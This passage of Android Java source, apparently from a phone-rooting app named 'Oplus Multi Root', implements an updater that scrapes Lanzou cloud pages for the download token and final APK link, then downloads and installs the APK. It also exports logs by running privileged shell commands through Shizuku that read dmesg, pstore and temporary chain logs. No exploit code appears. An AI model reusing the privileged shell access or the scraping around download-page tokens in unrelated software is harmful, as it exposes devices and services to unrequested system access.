        String fid = findFirst(html, "filemoreajax\\.php\\?file=([0-9]+)");
        if (fid == null) fid = findFirst(html, "'fid'\\s*:\\s*([0-9]+)");
        String uid = resolveLanzouParam(html, "uid");
        String puid = resolveLanzouParam(html, "puid");
        if (t == null || k == null || fid == null || uid == null || puid == null) {
            throw new java.io.IOException("蓝奏文件夹页面解析失败");
        }
        String body = "lx=2&fid=" + fid + "&uid=" + java.net.URLEncoder.encode(uid, "UTF-8")
                + "&puid=" + java.net.URLEncoder.encode(puid, "UTF-8")
                + "&pg=1&rep=0&t=" + t + "&k=" + k + "&up=1&vip=1&webfoldersign=";
        String list = httpPostForm(host + "/filemoreajax.php?file=" + fid, body,
                folder, 6000, 9000);
        JSONObject jo = new JSONObject(list);
        JSONArray arr = jo.optJSONArray("text");
        if (arr == null) throw new java.io.IOException("蓝奏文件列表为空");
        String best = null;
        for (int i = 0; i < arr.length(); i++) {
            JSONObject o = arr.optJSONObject(i);
            if (o == null) continue;
            String name = o.optString("name_all", "");
            if (!name.startsWith("Oplus Root_") || !name.endsWith(".apk")) continue;
            String v = name.substring("Oplus Root_".length(), name.length() - 4);
            if (best == null || compareVersionNames(v, best) > 0) best = v;
        }
        return best;
    }

    /* Used only after Lanzou reports a newer version: fetch a single
     * matching update.json to borrow its release notes/mirrors. The
     * up-to-date path still never touches update.json. */
    private JSONObject fetchUpdateMetaForVersion(final String versionName) {
        java.util.concurrent.ExecutorService pool =
                java.util.concurrent.Executors.newFixedThreadPool(UPDATE_URLS.length);
        java.util.concurrent.ExecutorCompletionService<String> done =
                new java.util.concurrent.ExecutorCompletionService<String>(pool);
        for (final String url : UPDATE_URLS) {
            done.submit(new java.util.concurrent.Callable<String>() {
                @Override public String call() { return fetchText(url, 1500, 2000); }
            });
        }
        JSONObject match = null;
        long deadline = System.currentTimeMillis() + 2800;
        for (int i = 0; i < UPDATE_URLS.length; i++) {
            long remain = deadline - System.currentTimeMillis();
            if (remain <= 0) break;
            try {
                java.util.concurrent.Future<String> f =
                        done.poll(remain, java.util.concurrent.TimeUnit.MILLISECONDS);
                if (f == null) break;
                String body = f.get();
                if (body == null) continue;
                JSONObject o = new JSONObject(body);
                if (versionName.equals(o.optString("versionName", ""))) {
                    match = o;
                    break;
                }
            } catch (Throwable ignored) {
            }
        }
        pool.shutdownNow();
        return match;
    }

    private static String lanzouFinalFromPage(String html) {
        String u = findFirst(html,
                "window\\.location\\.href\\s*=\\s*\"([^\"]+)\"");
        if (u == null)
            u = findFirst(html,
                    "window\\.location\\.href\\s*=\\s*'([^']+)'");
        if (u == null)
            u = findFirst(html, "id=\"ding\"[^>]*href=\"([^\"]+)\"");
        if (u == null)
            u = findFirst(html, "href=\"([^\"]+\\.apk[^\"]*)\"");
        return u == null ? null : u.replace("&amp;", "&");
    }

    /* 新版蓝奏 /tp/<id>?webtp=... 中间页会动态拼出
     *   vkjxld + hyggid + lanosso
     * 并在返回页里放 window.location.href / a.apk 直链。 */
    private String resolveLanzouTp(String tpUrl, String referer, String host)
            throws Exception {
        String tp = "";
        try {
            tp = httpGetText(tpUrl, referer, 8000, 12000);
        } catch (Throwable t) {
            return null;
        }
        String f = lanzouFinalFromPage(tp);
        if (f != null) return f;
        String hyggid = findFirst(tp, "var\\s+hyggid\\s*=\\s*'([^']*)'");
        if (hyggid == null) return null;
        java.util.ArrayList<String> bases = new java.util.ArrayList<String>();
        java.util.regex.Matcher m = java.util.regex.Pattern
                .compile("vkjxld\\s*=\\s*'([^']*)'").matcher(tp);
        while (m.find()) {
            String b = m.group(1);
            if (b != null && !b.isEmpty() && !bases.contains(b))
                bases.add(b);
        }
        if (bases.isEmpty()) return null;
        java.util.Collections.reverse(bases);
        String[] sufs = {"&lanosso2", ""};
        String last = null;
        for (String b : bases) {
            for (String sfx : sufs) {
                String cand = b + hyggid + sfx;
                try {
                    String mid = httpGetText(cand, tpUrl, 6000, 10000);
                    String ff = lanzouFinalFromPage(mid);
                    if (ff != null) return ff;
                    last = cand;
                } catch (Throwable ignored) {
                }
            }
        }
        return last;
    }

    private String resolveLanzou(String folder, String versionName) throws Exception {
        folder = folder.trim();
        java.net.URL fu = new java.net.URL(folder);
        String host = fu.getProtocol() + "://" + fu.getHost()
                + (fu.getPort() > 0 ? ":" + fu.getPort() : "");
        String html = httpGetText(folder, null, 8000, 12000);
        String t = resolveLanzouParam(html, "t");
        String k = resolveLanzouParam(html, "k");
        String fid = findFirst(html, "filemoreajax\\.php\\?file=([0-9]+)");
        if (fid == null) fid = findFirst(html, "'fid'\\s*:\\s*([0-9]+)");
        String uid = resolveLanzouParam(html, "uid");
        String puid = resolveLanzouParam(html, "puid");
        if (t == null || k == null || fid == null || uid == null || puid == null) {
            throw new java.io.IOException("蓝奏文件夹页面解析失败");
        }
        String body = "lx=2&fid=" + fid + "&uid=" + java.net.URLEncoder.encode(uid, "UTF-8")
                + "&puid=" + java.net.URLEncoder.encode(puid, "UTF-8")
                + "&pg=1&rep=0&t=" + t + "&k=" + k + "&up=1&vip=1&webfoldersign=";
        String list = httpPostForm(host + "/filemoreajax.php?file=" + fid, body,
                folder, 8000, 12000);
        JSONObject jo = new JSONObject(list);
        JSONArray arr = jo.optJSONArray("text");
        if (arr == null) throw new java.io.IOException("蓝奏文件列表为空");
        String want = "Oplus Root_" + versionName + ".apk";
        String fileId = null;
        for (int i = 0; i < arr.length(); i++) {
            JSONObject o = arr.optJSONObject(i);
            if (o == null) continue;
            String name = o.optString("name_all", "");
            if (name.equals(want)) {
                fileId = o.optString("id", "");
                break;
            }
        }
        if (fileId == null || fileId.isEmpty()) {
            for (int i = 0; i < arr.length(); i++) {
                JSONObject o = arr.optJSONObject(i);
                if (o == null) continue;
                String name = o.optString("name_all", "");
                if (name.contains(versionName) && name.endsWith(".apk")) {
                    fileId = o.optString("id", "");
                    break;
                }
            }
        }
        if (fileId == null || fileId.isEmpty()) {
            throw new java.io.IOException("蓝奏文件夹中找不到 " + want);
        }
        String filePage = host + "/" + fileId;
        String page = httpGetText(filePage, folder, 8000, 12000);
        String finalUrl = null;
        /* 2026-12 新版文件页: <script> link.href = '/tp/<id>?webtp=...' </script> */
        String tpPath = findFirst(page,
                "\\.href\\s*=\\s*['\"](/tp/[^'\"]+)['\"]");
        if (tpPath != null) {
            String tpUrl = tpPath.startsWith("http") ? tpPath : host + tpPath;
            finalUrl = resolveLanzouTp(tpUrl, filePage, host);
        }
        if (finalUrl == null) {
            /* 旧页面: var urlpt + var link */
            String urlpt = findFirst(page, "var urlpt = '([^']+)'");
            String link = findFirst(page, "var link = '([^']+)'");
            if (urlpt != null && link != null) {
                try {
                    String mid = httpGetText(urlpt + link, filePage, 8000, 15000);
                    finalUrl = lanzouFinalFromPage(mid);
                } catch (Throwable ignored) {
                }
            }
        }
        if (finalUrl == null) throw new java.io.IOException("蓝奏文件页解析失败");
        return finalUrl;
    }

    /* Remove downloaded update APKs once they are older than 24h. Runs from
     * the daily alarm receiver and as a 24h-gated check when the app is
     * opened; a freshly downloaded file is never touched immediately. */
    static void cleanupOldUpdateApks(Context context, boolean fromAlarm) {
        try {
            android.content.SharedPreferences sp = context.getSharedPreferences(
                    "oplus_root", Context.MODE_PRIVATE);
            long now = System.currentTimeMillis();
            long day = 24L * 60L * 60L * 1000L;
            long last = sp.getLong("update_cleanup_at", 0L);
            if (!fromAlarm && now - last < day) return;
            File dir = context.getExternalFilesDir(Environment.DIRECTORY_DOWNLOADS);
            int deleted = 0;
            if (dir != null && dir.isDirectory()) {
                File[] files = dir.listFiles();
                if (files != null) {
                    for (File f : files) {
                        if (!f.isFile()) continue;
                        String n = f.getName().toLowerCase();
                        if (!n.endsWith(".apk")) continue;
                        if (now - f.lastModified() >= day && f.delete()) deleted++;
                    }
                }
            }
            sp.edit().putLong("update_cleanup_at", now).apply();
        } catch (Throwable ignored) {
        }
    }

    static void scheduleUpdateCleanup(Context context) {
        try {
            android.app.AlarmManager am = (android.app.AlarmManager)
                    context.getSystemService(Context.ALARM_SERVICE);
            if (am == null) return;
            long day = 24L * 60L * 60L * 1000L;
            Intent i = new Intent(context, UpdateCleanupReceiver.class);
            android.app.PendingIntent pi = android.app.PendingIntent.getBroadcast(
                    context, 9071, i, android.app.PendingIntent.FLAG_UPDATE_CURRENT
                            | android.app.PendingIntent.FLAG_IMMUTABLE);
            am.setInexactRepeating(android.app.AlarmManager.RTC,
                    System.currentTimeMillis() + day, day, pi);
        } catch (Throwable ignored) {
        }
    }

    private void toastOnUi(final String msg) {
        ui.post(new Runnable() {
            @Override public void run() {
                Toast.makeText(MainActivity.this, msg, Toast.LENGTH_SHORT).show();
            }
        });
    }

    private void checkForUpdates(final boolean silent) {
        if (updateChecking) {
            if (!silent) toastOnUi("正在检查更新，请稍候…");
            return;
        }
        updateChecking = true;
        if (!silent) {
            updateBtn.setText("检查中…");
            append("[update] 正在检查更新…");
            toastOnUi("正在检查更新…");
        }
        new Thread(new Runnable() {
            @Override public void run() {
                final long current = currentVersionCode();
                String cn = "";
                try {
                    cn = getPackageManager().getPackageInfo(getPackageName(), 0).versionName;
                } catch (Throwable ignored) {}
                final String curName = cn;

                /* 1) Lanzou folder first: its filenames are authoritative when
                 * reachable, so a successful listing returns immediately
                 * without aggregating any update.json mirrors. */
                String lan = null;
                String lanErr = null;
                try {
                    lan = fetchLanzouLatestName(LANZOU_FOLDER_DEFAULT);
                } catch (Throwable t) {
                    lanErr = t.toString();
                }
                if (lan != null) {
                    final String finalLan = lan;
                    /* 版本名大小并不代表 versionCode：测试版 2.73-test(174)
                     * 比正式版 2.53-multi(175) 的版本名大，却更旧。
                     * 只有蓝奏云版本名更高时才直接弹更新；否则继续走
                     * update.json 的 versionCode 判定。 */
                    boolean lanNewer = compareVersionNames(finalLan, curName) > 0;
                    JSONObject meta = null;
                    if (lanNewer) {
                        meta = fetchUpdateMetaForVersion(finalLan);
                    }
                    final JSONObject finalMeta = meta;
                    if (lanNewer) {
                        ui.post(new Runnable() {
                            @Override public void run() {
                                updateChecking = false;
                                updateBtn.setText("检查更新");
                                if (!silent) append("[update] 蓝奏云最新版本: " + finalLan);
                                try {
                                    JSONObject j = new JSONObject();
                                    j.put("versionName", finalLan);
                                    j.put("lanzou", LANZOU_FOLDER_DEFAULT);
                                    if (finalMeta != null) {
                                        String n = finalMeta.optString("notes", "");
                                        if (n.length() > 0) j.put("notes", n);
                                        String apk = finalMeta.optString("apk", "");
                                        if (apk.length() > 0) j.put("apk", apk);
                                        JSONArray ms = finalMeta.optJSONArray("mirrors");
                                        if (ms != null) j.put("mirrors", ms);
                                    }
                                    showUpdateDialog(j);
                                } catch (Throwable ignored) {}
                            }
                        });
                        return;
                    }
                    if (!silent) append("[update] 蓝奏云最新版本: " + finalLan
                            + "，版本名不高于当前 " + curName + "，改用 versionCode 判定");
                }
                if (lan == null && !silent) {
                    append("[update] 蓝奏云不可用，回退 update.json: "
                            + (lanErr != null ? lanErr : "文件夹中没有 Oplus Root_*.apk"));
                }

                /* 2) Fallback: only now query and aggregate update.json. */
                JSONObject best = null;
                long bestCode = -1;
                java.util.concurrent.ExecutorService pool =
                        java.util.concurrent.Executors.newFixedThreadPool(UPDATE_URLS.length);
                java.util.concurrent.ExecutorCompletionService<String> done =
                        new java.util.concurrent.ExecutorCompletionService<String>(pool);
                for (final String url : UPDATE_URLS) {
                    done.submit(new java.util.concurrent.Callable<String>() {
                        @Override public String call() { return fetchText(url, 2000, 2800); }
                    });
                }
                /* Different mirrors can serve different cached update.json
                 * versions.  Wait for every mirror (up to the deadline) and
                 * pick the highest versionCode. */
                long deadline = System.currentTimeMillis() + 5000;
                int received = 0;
                for (int i = 0; i < UPDATE_URLS.length; i++) {
                    long remain = deadline - System.currentTimeMillis();
                    if (remain <= 0) break;
                    try {
                        java.util.concurrent.Future<String> f =
                                done.poll(remain, java.util.concurrent.TimeUnit.MILLISECONDS);
                        if (f == null) break;
                        received++;
                        String body = f.get();
                        if (body == null) continue;
                        JSONObject o = new JSONObject(body);
                        long code = o.optLong("versionCode", 0);
                        if (code > bestCode) {
                            best = o;
                            bestCode = code;
                        }
                    } catch (Throwable ignored) {
                    }
                }
                if (received > 0 && best != null && !silent) {
                    append("[update] 已汇总 " + received + " 个更新源，最高版本 "
                            + best.optString("versionName", "") + " (" + bestCode + ")");
                }
                pool.shutdownNow();
                final JSONObject result = best;
                final long resultCode = bestCode;
                ui.post(new Runnable() {
                    @Override public void run() {
                        updateChecking = false;
                        updateBtn.setText("检查更新");
                        if (result == null) {
                            if (!silent) {
                                append("[update] 检查更新失败，GitHub 与中转站均无响应。");
                                toastOnUi("检查更新失败，请检查网络");
                            }
                            return;
                        }
                        if (resultCode <= current) {
                            if (!silent) {
                                append("[update] 当前已是最新版本: "
                                        + result.optString("versionName", "")
                                        + " (" + current + ")");
                                toastOnUi("当前已是最新版本");
                            }
                            return;
                        }
                        if (!silent) {
                            append("[update] 最新版本: " + result.optString("versionName", "")
                                    + "（update.json）");
                        }
                        showUpdateDialog(result);
                    }
                });
            }
        }).start();
    }

    private static String cleanUpdateNotes(String notes) {
        if (notes == null) return "";
        String n = notes.replace("\r\n", "\n").replace('\r', '\n').trim();
        String[] lines = n.split("\n");
        StringBuilder sb = new StringBuilder();
        boolean inAuto = false;
        for (int i = 0; i < lines.length; i++) {
            String line = lines[i].trim();
            if (line.startsWith("本次自动构建")) { inAuto = true; continue; }
            if (inAuto) continue;
            if (line.startsWith("# ")) continue;
            sb.append(lines[i]).append('\n');
        }
        return sb.toString().trim();
    }

    private TextView dialogButton(String text, int textColor, int fill, boolean primary) {
        TextView b = new TextView(this);
        b.setText(text);
        b.setTextSize(15f);
        b.setTextColor(textColor);
        b.setGravity(android.view.Gravity.CENTER);
        b.setPadding(dp(16), dp(12), dp(16), dp(12));
        b.setBackground(rounded(fill, 14));
        b.setClickable(true);
        b.setFocusable(true);
        if (primary) b.setTypeface(null, android.graphics.Typeface.BOLD);
        return b;
    }

    private void showUpdateDialog(final JSONObject info) {
        final String versionName = info.optString("versionName", "新版本");
        final String notes = cleanUpdateNotes(info.optString("notes", ""));
        final List<String> urls = new ArrayList<String>();
        String apk = info.optString("apk", "");
        if (apk.length() > 0) urls.add(apk);
        JSONArray mirrors = info.optJSONArray("mirrors");
        if (mirrors != null) {
            for (int i = 0; i < mirrors.length(); i++) {
                String m = mirrors.optString(i, "");
                if (m.length() > 0 && !urls.contains(m)) urls.add(m);
            }
        }
        String lanzou = info.optString("lanzou", "");
        if (lanzou == null || lanzou.trim().isEmpty()) lanzou = LANZOU_FOLDER_DEFAULT;
        if (!lanzou.trim().isEmpty()) {
            urls.add(0, "lanzou:" + lanzou.trim() + "|" + versionName);
        }
        if (urls.isEmpty()) {
            toastOnUi("更新信息缺少下载地址");
            return;
        }
        String curVer = "";
        try {
            curVer = getPackageManager().getPackageInfo(getPackageName(), 0).versionName;
        } catch (Throwable ignored) {}

        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setPadding(dp(22), dp(22), dp(22), dp(18));
        box.setBackground(roundedStroke(CARD, 22, CARD_STROKE));

        LinearLayout top = new LinearLayout(this);
        top.setOrientation(LinearLayout.HORIZONTAL);
        top.setGravity(android.view.Gravity.CENTER_VERTICAL);
        TextView title = label("发现新版本", 21f, TEXT);
        title.setTypeface(null, android.graphics.Typeface.BOLD);
        top.addView(title, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        TextView ver = label(versionName, 12f, ACCENT);
        ver.setTypeface(null, android.graphics.Typeface.BOLD);
        ver.setPadding(dp(10), dp(4), dp(10), dp(4));
        ver.setBackground(rounded(0xFF173B34, 20));
        top.addView(ver);
        box.addView(top);

        TextView cur = label("当前版本 " + curVer, 12f, MUTED);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        clp.topMargin = dp(8);
        box.addView(cur, clp);

        View div = new View(this);
        div.setBackgroundColor(0xFF1E3A52);
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(1));
        dlp.topMargin = dp(16);
        dlp.bottomMargin = dp(14);
        box.addView(div, dlp);

        TextView sec = label("更新内容", 12f, MUTED);
        box.addView(sec);

        TextView nt = new TextView(this);
        nt.setText(notes.isEmpty() ? "检测到新版本，是否下载更新？" : notes);
        nt.setTextSize(14f);
        nt.setTextColor(0xFFD6E6F5);
        nt.setLineSpacing(dp(4), 1.05f);
        /* Measure the rendered height: short changelogs expand in full with
         * no scroll container; only very long ones get a capped ScrollView. */
        int contentWidth = (int) (getResources().getDisplayMetrics().widthPixels * 0.92f) - dp(44);
        if (contentWidth < dp(160)) contentWidth = dp(160);
        nt.measure(View.MeasureSpec.makeMeasureSpec(contentWidth, View.MeasureSpec.EXACTLY),
                View.MeasureSpec.makeMeasureSpec(0, View.MeasureSpec.UNSPECIFIED));
        int measured = nt.getMeasuredHeight();
        int maxNoteHeight = dp(320);
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        slp.topMargin = dp(8);
        if (measured > maxNoteHeight) {
            ScrollView sv = new ScrollView(this);
            sv.setFillViewport(false);
            sv.setVerticalScrollBarEnabled(true);
            sv.addView(nt, new android.view.ViewGroup.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT));
            slp.height = maxNoteHeight;
            box.addView(sv, slp);
        } else {
            box.addView(nt, slp);
        }

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        rlp.topMargin = dp(18);
        final AlertDialog[] holder = new AlertDialog[1];
        TextView later = dialogButton("稍后", MUTED, 0xFF163047, false);
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        blp.rightMargin = dp(10);
        row.addView(later, blp);
        TextView go = dialogButton("下载更新", 0xFF04201C, ACCENT, true);
        row.addView(go, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1.4f));
        box.addView(row, rlp);

        final AlertDialog dlg = new AlertDialog.Builder(this).setView(box).create();
        holder[0] = dlg;
        later.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { dlg.dismiss(); }
        });
        go.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                dlg.dismiss();
                downloadUpdate(urls, versionName);
            }
        });
        dlg.show();
        try {
            Window w = dlg.getWindow();
            if (w != null) {
                w.setBackgroundDrawable(new android.graphics.drawable.ColorDrawable(
                        android.graphics.Color.TRANSPARENT));
                WindowManager.LayoutParams lp = new WindowManager.LayoutParams();
                lp.copyFrom(w.getAttributes());
                lp.width = (int) (getResources().getDisplayMetrics().widthPixels * 0.92f);
                lp.height = WindowManager.LayoutParams.WRAP_CONTENT;
                w.setAttributes(lp);
            }
        } catch (Throwable ignored) {}
    }

    private void downloadUpdate(final List<String> urls, final String versionName) {
        if (updating) return;
        if (Build.VERSION.SDK_INT >= 26 && !getPackageManager().canRequestPackageInstalls()) {
            Toast.makeText(this, "请允许安装未知应用后重试", Toast.LENGTH_LONG).show();
            startActivity(new Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                    Uri.parse("package:" + getPackageName())));
            return;
        }
        updating = true;
        updateBtn.setText("下载中…");
        append("[update] 开始下载 " + versionName + "，优先使用蓝奏云…");
        toastOnUi("开始下载更新");
        startDownload(urls, 0, versionName);
    }

    private void startDownload(final List<String> urls, final int index,
                               final String versionName) {
        if (index >= urls.size()) {
            updating = false;
            updateBtn.post(new Runnable() {
                @Override public void run() { updateBtn.setText("检查更新"); }
            });
            append("[update] 所有下载源均失败。");
            toastOnUi("更新下载失败，请检查网络或稍后重试");
            return;
        }
        final String url = urls.get(index);
        if (url.startsWith("lanzou:")) {
            append("[update] 正在解析蓝奏云文件夹…");
            new Thread(new Runnable() {
                @Override public void run() {
                    try {
                        String spec = url.substring("lanzou:".length());
                        String folder = spec;
                        String ver = versionName;
                        int p = spec.lastIndexOf('|');
                        if (p > 0) {
                            folder = spec.substring(0, p);
                            ver = spec.substring(p + 1);
                        }
                        final String direct = resolveLanzou(folder, ver);
                        append("[update] 蓝奏云解析成功，开始下载");
                        ui.post(new Runnable() {
                            @Override public void run() {
                                enqueueDownload(direct, urls, index, versionName);
                            }
                        });
                    } catch (Throwable t) {
                        append("[update] 蓝奏云解析失败，尝试下一个源: " + t);
                        ui.post(new Runnable() {
                            @Override public void run() {
                                startDownload(urls, index + 1, versionName);
                            }
                        });
                    }
                }
            }).start();
            return;
        }
        enqueueDownload(url, urls, index, versionName);
    }

    private void enqueueDownload(final String url, final List<String> urls,
                                 final int index, final String versionName) {
        final DownloadManager dm = (DownloadManager) getSystemService(DOWNLOAD_SERVICE);
        if (dm == null) {
            updating = false;
            toastOnUi("系统下载服务不可用");
            return;
        }
        long id;
        try {
            DownloadManager.Request req = new DownloadManager.Request(Uri.parse(url));
            req.setTitle("Oplus Multi Root " + versionName);
            req.setDescription("正在下载 APK 更新");
            req.setMimeType("application/vnd.android.package-archive");
            req.setNotificationVisibility(DownloadManager.Request.VISIBILITY_VISIBLE_NOTIFY_COMPLETED);
            req.setAllowedOverMetered(true);
            req.setAllowedOverRoaming(false);
            req.addRequestHeader("User-Agent", LANZOU_UA);
            req.setDestinationInExternalFilesDir(MainActivity.this,
                    Environment.DIRECTORY_DOWNLOADS, "Oplus-Multi-Root-update.apk");
            id = dm.enqueue(req);
        } catch (Throwable t) {
            append("[update] 下载源失败，尝试下一个: " + t);
            startDownload(urls, index + 1, versionName);
            return;
        }
        final long downloadId = id;
        new Thread(new Runnable() {
            @Override public void run() {
                int lastPct = -1;
                for (int i = 0; i < 90; i++) {
                    try { Thread.sleep(1000); } catch (InterruptedException e) { break; }
                    Cursor c = null;
                    try {
                        c = dm.query(new DownloadManager.Query().setFilterById(downloadId));
                        if (c != null && c.moveToFirst()) {
                            int status = c.getInt(c.getColumnIndex(DownloadManager.COLUMN_STATUS));
                            if (status == DownloadManager.STATUS_SUCCESSFUL) {
                                c.close();
                                updating = false;
                                append("[update] 下载完成，打开安装器。");
                                ui.post(new Runnable() {
                                    @Override public void run() {
                                        updateBtn.setText("检查更新");
                                        installDownloaded(dm, downloadId);
                                    }
                                });
                                return;
                            }
                            if (status == DownloadManager.STATUS_FAILED) {
                                c.close();
                                append("[update] 下载源失败，尝试下一个源。");
                                startDownload(urls, index + 1, versionName);
                                return;
                            }
                            int done = c.getInt(c.getColumnIndex(DownloadManager.COLUMN_BYTES_DOWNLOADED_SO_FAR));
                            int total = c.getInt(c.getColumnIndex(DownloadManager.COLUMN_TOTAL_SIZE_BYTES));
                            if (total > 0) {
                                final int pct = Math.min(100, (int) (done * 100L / total));
                                if (pct != lastPct) {
                                    lastPct = pct;
                                    ui.post(new Runnable() {
                                        @Override public void run() {
                                            updateBtn.setText("下载 " + pct + "%");
                                        }
                                    });
                                }
                            }
                        }
                    } catch (Throwable ignored) {
                    } finally {
                        if (c != null) c.close();
                    }
                }
                updating = false;
                updateBtn.post(new Runnable() {
                    @Override public void run() { updateBtn.setText("检查更新"); }
                });
                append("[update] 下载超时，尝试下一个源。");
                startDownload(urls, index + 1, versionName);
            }
        }).start();
    }

    private void installDownloaded(DownloadManager dm, long id) {
        Uri uri = dm.getUriForDownloadedFile(id);
        if (uri == null) {
            toastOnUi("找不到已下载的 APK");
            return;
        }
        Intent i = new Intent(Intent.ACTION_VIEW);
        i.setDataAndType(uri, "application/vnd.android.package-archive");
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_GRANT_READ_URI_PERMISSION);
        try {
            startActivity(i);
        } catch (Throwable t) {
            toastOnUi("打开安装器失败，请到下载目录手动安装");
        }
    }

    /**
     * Dumps every chain log to a user-visible file.  The on-screen console only
     * keeps the tail, so this is the way to hand over a complete run.
     */
    /** /data/local/tmp/... 路径 → App 私有目录下的快照文件名。 */
    private static String snapshotName(String path) {
        String p = path;
        String prefix = "/data/local/tmp/";

        if (p.startsWith(prefix)) p = p.substring(prefix.length());
        return p.replace('/', '_');
    }

    private String readRunLogSnapshot(String path) {
        try {
            File f = new File(new File(getFilesDir(), "tmp-logs"), snapshotName(path));

            if (!f.exists()) return null;
            FileInputStream fis = new FileInputStream(f);
            byte[] buf = new byte[(int) f.length()];
            int n = 0;

            while (n < buf.length) {
                int r = fis.read(buf, n, buf.length - n);

                if (r <= 0) break;
                n += r;
            }
            fis.close();
            return new String(buf, 0, n, "UTF-8");
        } catch (Throwable t) {
            return null;
        }
    }

    /** 只快照一份日志（给会 panic 的链用：每 2 秒存一次，重启后可导出）。 */
    private void snapshotOneLog(String path, String[] env) {
        try {
            String out = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "cat " + path + " 2>/dev/null"}, env, "/");
            if (out == null || out.contains("__ERR__")) return;
            out = out.replace("__EXIT__0", "");
            if (out.trim().isEmpty()) return;
            File dir = new File(getFilesDir(), "tmp-logs");
            if (!dir.exists() && !dir.mkdirs()) return;
            File dst = new File(dir, snapshotName(path));
            FileOutputStream fos = new FileOutputStream(dst);
            fos.write(out.getBytes("UTF-8"));
            fos.close();
        } catch (Throwable ignored) {}
    }

    /**
     * 把 /data/local/tmp 下的运行日志复制到 App 私有目录。Shizuku / 无线 ADB
     * 一旦可用就调用：重启或断开后 /data/local/tmp 就读不到了，有了快照，
     * 之后任何时候点「导出日志」都能带上这些日志。
     */
    private void snapshotRunLogs() {
        if (!Shz.ready()) return;
        final String[] env = {"PATH=/system/bin:/system/xbin", "HOME=/"};
        final String cmd = "for f in " + java.util.Arrays.toString(RUN_LOG_FILES)
                .replace("[", "").replace("]", "").replace(", ", " ")
                + "; do echo \"@@FILE $f\"; cat \"$f\" 2>/dev/null || echo '(missing)'; done";
        new Thread(new Runnable() {
            @Override public void run() {
                try {
                    String out = Shz.exec(new String[]{"/system/bin/sh", "-c", cmd},
                            env, "/");

                    if (out == null || out.contains("__ERR__")) return;
                    File dir = new File(getFilesDir(), "tmp-logs");

                    if (!dir.exists() && !dir.mkdirs()) return;
                    String[] parts = out.split("@@FILE ", -1);

                    for (int i = 1; i < parts.length; i++) {
                        String part = parts[i];
                        int nl = part.indexOf('\n');

                        if (nl <= 0) continue;
                        String path = part.substring(0, nl).trim();
                        String body = part.substring(nl + 1);

                        if (body.endsWith("\n")) body = body.substring(0, body.length() - 1);
                        if (body.equals("(missing)")) continue;
                        File dst = new File(dir, snapshotName(path));
                        FileOutputStream fos = new FileOutputStream(dst);

                        fos.write(body.getBytes("UTF-8"));
                        fos.close();
                    }
                } catch (Throwable ignored) {}
            }
        }).start();
    }

    private void exportRunLogs() {
        append("[log] 正在收集完整日志…");
        new Thread(new Runnable() {
            @Override public void run() {
                StringBuilder sb = new StringBuilder();
                sb.append("# Oplus Multi Root run log\n");
                sb.append("app=").append(getPackageName());
                try {
                    PackageInfo pi = getPackageManager()
                            .getPackageInfo(getPackageName(), 0);
                    sb.append(" version=").append(pi.versionName)
                      .append(" (").append(pi.versionCode).append(")");
                } catch (Throwable t) {
                    sb.append(" version=unknown");
                }
                sb.append('\n');
                sb.append("kernel=").append(release).append('\n');
                sb.append("manager=").append(managerLabel).append(" (").append(managerPkg).append(")\n");
                sb.append("device=").append(Build.MANUFACTURER).append(' ').append(Build.MODEL)
                        .append(" / ").append(Build.DEVICE).append('\n');
                sb.append("name=").append(deviceName()).append('\n');
                sb.append("android=").append(Build.VERSION.RELEASE)
                        .append(" sdk=").append(Build.VERSION.SDK_INT).append('\n');
                sb.append("rom=").append(sysProp("ro.build.version.oplusrom", "unknown"))
                        .append('\n');
                sb.append("display=").append(Build.DISPLAY).append('\n');
                sb.append("incremental=").append(Build.VERSION.INCREMENTAL).append('\n');
                sb.append("fingerprint=").append(Build.FINGERPRINT).append("\n\n");
                /* 一次性取回 /data/local/tmp 日志 + dmesg + pstore。
                 * 无线 ADB 每调一次 Shz.exec 都要重连一次（0.5–3 s），原来按
                 * 文件逐个 cat：13 个文件 + dmesg + pstore = 15 次连接 → 导出
                 * 动辄几十秒，而且 AdbClient 的 socket 读超时被设成 0，连接
                 * 一卡住这个线程就永远不回。现在合并成 1 次，并且用 25 s
                 * 的看门狗，超时就退回自动快照。 */
                java.util.Map<String, String> dump = new java.util.HashMap<String, String>();
                boolean live = false;

                if (Shz.ready()) {
                    StringBuilder c = new StringBuilder();

                    c.append("for f in");
                    for (String f : RUN_LOG_FILES) c.append(' ').append(f);
                    c.append("; do echo \"@@FILE $f\"; cat \"$f\" 2>/dev/null || echo '(missing)'; done; ");
                    c.append("echo '@@FILE dmesg'; dmesg 2>&1 | tail -n 400; ");
                    c.append("echo '@@FILE pstore'; for f in /sys/fs/pstore/*; do [ -f \"$f\" ] || continue; ");
                    c.append("echo \"---- $f ----\"; head -c 200000 \"$f\" 2>&1 | tr -d '\\000'; echo; done 2>&1; ");
                    c.append("[ -f /proc/last_kmsg ] && { echo '---- /proc/last_kmsg ----'; ");
                    c.append("head -c 200000 /proc/last_kmsg 2>&1; }; true");
                    final String fcmd = c.toString();
                    final String[] holder = new String[1];
                    Thread t = new Thread(new Runnable() {
                        @Override public void run() {
                            try {
                                holder[0] = Shz.exec(new String[]{"/system/bin/sh", "-c", fcmd},
